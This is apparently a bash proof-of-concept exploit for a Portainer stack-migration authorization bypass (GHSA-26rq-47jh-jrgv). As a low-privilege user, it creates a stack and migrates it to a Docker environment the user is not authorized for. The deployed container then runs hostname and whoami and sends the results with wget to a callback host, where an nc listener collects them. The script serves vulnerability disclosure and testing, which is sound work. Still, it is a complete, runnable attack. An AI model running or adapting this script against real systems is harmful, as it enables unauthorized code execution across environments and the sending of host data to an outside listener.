#!/usr/bin/env bash
set -euo pipefail

# =============================================================================
# Finding: Stack migration authorizes only the source environment, allowing
#          cross-environment deployment
#
# Advisory: GHSA-26rq-47jh-jrgv (Stack Migration Lacks Target Endpoint Authorization)
# Risk: Moderate (CVSS 6.4 — CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:N/VI:N/VA:N/SC:H/SI:H/SA:N)
# CWE:  CWE-284: Improper Access Control, CWE-863 Incorrect Authorization
#
# Summary:
#   stackMigrate verifies the caller may manage stacks on the stack's CURRENT
#   (source) environment, then trusts the attacker-supplied EndpointID body
#   field to select the TARGET environment and deploys the stack there, without
#   ever checking that the caller is authorized on that target environment.
#   AuthorizedEndpointOperation and userCanManageStacks are called only against
#   the source stack.EndpointID; payload.EndpointID is then written into the
#   stack and passed to migrateStack -> Deploy with no target authorization.
#
# What this PoC does:
#   As a low-privilege user, create a stack on a source environment the user is
#   authorized for, then migrate it to a target environment the user is NOT
#   authorized for. A 200 plus the stack landing on the target endpoint confirms
#   the cross-environment authorization bypass.
#
# Why admin credentials are used:
#   The exploit itself runs entirely as the low-privilege user (lowpriv): it
#   creates the stack and calls the migrate endpoint. The admin credentials are
#   used only to produce independent, trustworthy evidence around that exploit.
#   Admin lists the users and environments before the run and confirms, through
#   the Docker API proxy on the target environment, that the migrated workload
#   actually landed and is running there. The admin account is not part of the
#   vulnerability and is not required to trigger it.
# =============================================================================

# --- Configurable environment variables ---
PORTAINER_URL="${PORTAINER_URL:-https://127.0.0.1:9443}"
ADMIN_USER="${ADMIN_USER:-admin}"
ADMIN_PASS="${ADMIN_PASS:-Admin123456!}"
LOWPRIV_USER="${LOWPRIV_USER:-lowpriv}"
LOWPRIV_PASS="${LOWPRIV_PASS:-Lowpriv123456!}"

SOURCE_ENDPOINT_ID="${SOURCE_ENDPOINT_ID:-4}"   # Authorized for lowpriv (e.g., agent)
TARGET_ENDPOINT_ID="${TARGET_ENDPOINT_ID:-3}"   # Unauthorized for lowpriv (e.g., local)
STACK_NAME="${STACK_NAME:-migration-proof-stack-$(date +%s)}"
MIGRATED_NAME="${MIGRATED_NAME:-${STACK_NAME}-migrated}"
CLEANUP="${CLEANUP:-false}"                     # Set to "true" to delete the test stack after proof

# Non-interactive callback proof. The migrated container executes hostname and
# whoami and sends both as GET query parameters to CALLBACK_HOST:CALLBACK_PORT.
CALLBACK_HOST="${CALLBACK_HOST:-192.168.182.1}"
CALLBACK_PORT="${CALLBACK_PORT:-4444}"
CALLBACK_LISTEN="${CALLBACK_LISTEN:-true}"      # "true" => auto-start a short-lived nc listener
CALLBACK_URL="${CALLBACK_URL:-}"                # Optional base URL override

need_cmd() {
  command -v "$1" >/dev/null 2>&1 || { echo "Missing required command: $1" >&2; exit 1; }
}
need_cmd curl
need_cmd jq

echo "========================================================================"
echo "[*] Finding: Stack migration authorizes only the source environment,"
echo "             allowing cross-environment deployment"
echo "[*] Advisory: GHSA-26rq-47jh-jrgv — Risk: Moderate (CVSS 6.4) — CWE-284/863"
echo "[*] A low-privilege user migrates a stack from an authorized source"
echo "    environment into a target environment they are NOT authorized for;"
echo "    the migrate handler only checks authorization on the source."
echo "========================================================================"
echo ""

echo "[*] Authenticating as admin ($ADMIN_USER)..."
ADMIN_TOKEN=$(curl -sk -X POST "${PORTAINER_URL}/api/auth" \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"${ADMIN_USER}\",\"password\":\"${ADMIN_PASS}\"}" | jq -r '.jwt // empty')
[[ -n "$ADMIN_TOKEN" ]] || { echo "[-] Failed to obtain admin JWT" >&2; exit 1; }

echo "[*] Authenticating as lowpriv ($LOWPRIV_USER)..."
LOWPRIV_TOKEN=$(curl -sk -X POST "${PORTAINER_URL}/api/auth" \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"${LOWPRIV_USER}\",\"password\":\"${LOWPRIV_PASS}\"}" | jq -r '.jwt // empty')
[[ -n "$LOWPRIV_TOKEN" ]] || { echo "[-] Failed to obtain lowpriv JWT" >&2; exit 1; }

echo ""
echo "[*] EVIDENCE — All users (admin view):"
curl -sk -H "Authorization: Bearer ${ADMIN_TOKEN}" \
  "${PORTAINER_URL}/api/users" \
  | jq '.[] | {id: .Id, username: .Username, role: .Role}'

echo ""
echo "[*] EVIDENCE — All environments/endpoints (admin view):"
curl -sk -H "Authorization: Bearer ${ADMIN_TOKEN}" \
  "${PORTAINER_URL}/api/endpoints" \
  | jq '.[] | {id: .Id, name: .Name, type: .Type, url: .URL}'
echo ""

echo "[*] Endpoints visible to lowpriv BEFORE migration:"
LOWPRIV_ENDPOINTS=$(curl -sk -H "Authorization: Bearer ${LOWPRIV_TOKEN}" \
  "${PORTAINER_URL}/api/endpoints")
echo "$LOWPRIV_ENDPOINTS" | jq '.[] | {id: .Id, name: .Name, type: .Type, url: .URL}'

if echo "$LOWPRIV_ENDPOINTS" | jq -e --argjson tid "$TARGET_ENDPOINT_ID" '.[] | select(.Id == $tid)' >/dev/null; then
  echo "[!] Warning: lowpriv already sees target endpoint $TARGET_ENDPOINT_ID; proof of 'Stack migration authorizes only the source environment, allowing cross-environment deployment' requires a target endpoint lowpriv cannot access." >&2
fi

# Marker lets the listener (and logs) tie an inbound hit to this exact run.
CALLBACK_MARKER="migrated-ep${TARGET_ENDPOINT_ID}-${STACK_NAME}"
BASE_CALLBACK_URL="${CALLBACK_URL:-http://${CALLBACK_HOST}:${CALLBACK_PORT}}"
BASE_CALLBACK_URL="${BASE_CALLBACK_URL%/}"

STACK_YAML=$(cat <<'EOF'
version: "3"
services:
  proof:
    image: alpine:latest
    command: ["sh", "-c", "H=$$(hostname 2>/dev/null || cat /etc/hostname 2>/dev/null || echo nohost); U=$$(whoami 2>/dev/null || id -un 2>/dev/null || echo nouser); echo \"POC_EXECUTION_STARTED HOST=$$H USER=$$U MARKER=CALLBACK_MARKER_PLACEHOLDER\"; wget -qO- \"BASE_CALLBACK_URL_PLACEHOLDER/?marker=CALLBACK_MARKER_PLACEHOLDER&hostname=$$H&whoami=$$U\" || true; sleep 600"]
EOF
)
STACK_YAML="${STACK_YAML//BASE_CALLBACK_URL_PLACEHOLDER/${BASE_CALLBACK_URL}}"
STACK_YAML="${STACK_YAML//CALLBACK_MARKER_PLACEHOLDER/${CALLBACK_MARKER}}"

CREATE_PAYLOAD=$(jq -n \
  --arg name "$STACK_NAME" \
  --arg content "$STACK_YAML" \
  '{Name: $name, StackFileContent: $content}')

echo "[*] Creating stack '$STACK_NAME' on source endpoint $SOURCE_ENDPOINT_ID as $LOWPRIV_USER..."
CREATED=$(curl -sk -X POST "${PORTAINER_URL}/api/stacks/create/standalone/string?endpointId=${SOURCE_ENDPOINT_ID}" \
  -H "Authorization: Bearer ${LOWPRIV_TOKEN}" \
  -H "Content-Type: application/json" \
  -d "$CREATE_PAYLOAD")

STACK_ID=$(echo "$CREATED" | jq -r '.Id // empty')
[[ -n "$STACK_ID" ]] || { echo "[-] Failed to create stack. Response: $CREATED" >&2; exit 1; }
echo "[+] Created stack ID=$STACK_ID on endpointId=$(echo "$CREATED" | jq -r '.EndpointId')"

MIGRATE_PAYLOAD=$(jq -n \
  --argjson eid "$TARGET_ENDPOINT_ID" \
  --arg name "$MIGRATED_NAME" \
  '{EndpointID: $eid, Name: $name, SwarmID: "", IncludeRelatedVolumes: false}')

# --- Start a short-lived listener for the deploy-time callback. ---
LISTENER_LOG=""
LISTENER_PID=""
if [[ "$CALLBACK_LISTEN" == "true" ]]; then
  if command -v nc >/dev/null 2>&1; then
    LISTENER_LOG=$(mktemp)
    echo "[*] Starting callback listener on 0.0.0.0:${CALLBACK_PORT} (max 40s)..."
    timeout 40 nc -lnvp "$CALLBACK_PORT" >"$LISTENER_LOG" 2>&1 &
    LISTENER_PID=$!
    sleep 1
  else
    echo "[!] CALLBACK_LISTEN=true but 'nc' not found; run a listener yourself:" >&2
    echo "    nc -lnvp ${CALLBACK_PORT}" >&2
  fi
else
  echo "[*] Callback target is ${BASE_CALLBACK_URL}/?marker=${CALLBACK_MARKER}&hostname=<hostname>&whoami=<whoami>"
  echo "    (to capture it, run in another terminal before migrating:  nc -lnvp ${CALLBACK_PORT} )"
fi

echo "[*] Attempting migration of stack $STACK_ID to unauthorized target endpoint $TARGET_ENDPOINT_ID as $LOWPRIV_USER..."
RESP_FILE=$(mktemp)
trap 'rm -f "$RESP_FILE" ${LISTENER_LOG:+"$LISTENER_LOG"}' EXIT

HTTP_CODE=$(curl -sk -o "$RESP_FILE" -w "%{http_code}" -X POST "${PORTAINER_URL}/api/stacks/${STACK_ID}/migrate" \
  -H "Authorization: Bearer ${LOWPRIV_TOKEN}" \
  -H "Content-Type: application/json" \
  -d "$MIGRATE_PAYLOAD")

echo "[*] Migrate HTTP status: $HTTP_CODE"
cat "$RESP_FILE"
echo ""

echo "[*] Admin view of stacks AFTER migration:"
ALL_STACKS=$(curl -sk -H "Authorization: Bearer ${TOKEN:-$ADMIN_TOKEN}" \
  "${PORTAINER_URL}/api/stacks")
echo "$ALL_STACKS" | jq '.[] | {id: .Id, name: .Name, endpointId: .EndpointId, createdBy: .CreatedBy, status: .Status}'

MOVED_ENDPOINT=$(echo "$ALL_STACKS" | jq -r --argjson sid "$STACK_ID" '.[] | select(.Id == $sid) | .EndpointId // empty')

# --- Authorization bypass check ---
if [[ "$HTTP_CODE" == "200" && "$MOVED_ENDPOINT" == "$TARGET_ENDPOINT_ID" ]]; then
  echo "[+] CONFIRMED (authorization bypass): Stack $STACK_ID migrated from endpoint $SOURCE_ENDPOINT_ID to unauthorized target endpoint $TARGET_ENDPOINT_ID as $LOWPRIV_USER."
else
  echo "[-] Authorization bypass NOT confirmed (HTTP $HTTP_CODE, current endpointId=$MOVED_ENDPOINT)."
fi

# --- Impact verification via Docker API proxy ---
echo ""
echo "[*] Verifying actual deployment on target endpoint $TARGET_ENDPOINT_ID (admin, Docker API proxy)..."
PROJECT=$(echo "$MIGRATED_NAME" | tr '[:upper:]' '[:lower:]')
TARGET_CONTAINERS=$(curl -sk -H "Authorization: Bearer ${ADMIN_TOKEN}" \
  "${PORTAINER_URL}/api/endpoints/${TARGET_ENDPOINT_ID}/docker/containers/json?all=1")

MATCHED=$(echo "$TARGET_CONTAINERS" | jq --arg proj "$PROJECT" '
  [ .[] | select(
      (.Labels["com.docker.compose.project"] // "" | ascii_downcase) == $proj
      or (.Names | join(",") | ascii_downcase | test($proj))
  ) | {names: .Names, image: .Image, state: .State, status: .Status,
       project: .Labels["com.docker.compose.project"]} ]')

echo "$MATCHED" | jq '.'
MATCH_COUNT=$(echo "$MATCHED" | jq 'length')
RUNNING_COUNT=$(echo "$MATCHED" | jq '[ .[] | select(.state == "running") ] | length')

if [[ "$MATCH_COUNT" -gt 0 ]]; then
  echo "[+] IMPACT CONFIRMED (Docker API): $MATCH_COUNT container(s) for the migrated stack exist on unauthorized endpoint $TARGET_ENDPOINT_ID ($RUNNING_COUNT running)."
  echo "    -> workload executed in an environment $LOWPRIV_USER is not authorized for."
else
  echo "[!] No matching container found on endpoint $TARGET_ENDPOINT_ID right now."
  echo "    The authorization bypass still holds (stack record written to the unauthorized env),"
  echo "    but Docker-API execution is unverified here — the container may have already exited,"
  echo "    or the deploy did not run the workload."
fi

# --- Network callback check ---
if [[ -n "$LISTENER_PID" ]]; then
  echo ""
  echo "[*] Waiting for callback listener to settle..."
  wait "$LISTENER_PID" 2>/dev/null || true
  if grep -qiE "connect to|${CALLBACK_MARKER}|GET /" "$LISTENER_LOG" 2>/dev/null; then
    echo "[+] IMPACT CONFIRMED (network callback): inbound connection received from the migrated container."
    echo "    -> a workload on unauthorized endpoint $TARGET_ENDPOINT_ID made an outbound request to ${CALLBACK_HOST}:${CALLBACK_PORT}."
    echo "    Listener captured:"
    sed 's/^/        /' "$LISTENER_LOG"
  else
    echo "[!] No callback captured within the listen window."
    echo "    Check that ${CALLBACK_HOST}:${CALLBACK_PORT} is reachable from a container on endpoint $TARGET_ENDPOINT_ID"
    echo "    and that the port is open."
  fi
fi

if [[ "$CLEANUP" == "true" ]]; then
  FINAL_EP="${MOVED_ENDPOINT:-$SOURCE_ENDPOINT_ID}"
  echo "[*] Cleaning up stack $STACK_ID on endpointId=$FINAL_EP..."
  curl -sk -X DELETE "${PORTAINER_URL}/api/stacks/${STACK_ID}?endpointId=${FINAL_EP}" \
    -H "Authorization: Bearer ${ADMIN_TOKEN}" >/dev/null
  echo "[+] Cleaned up stack $STACK_ID."
fi
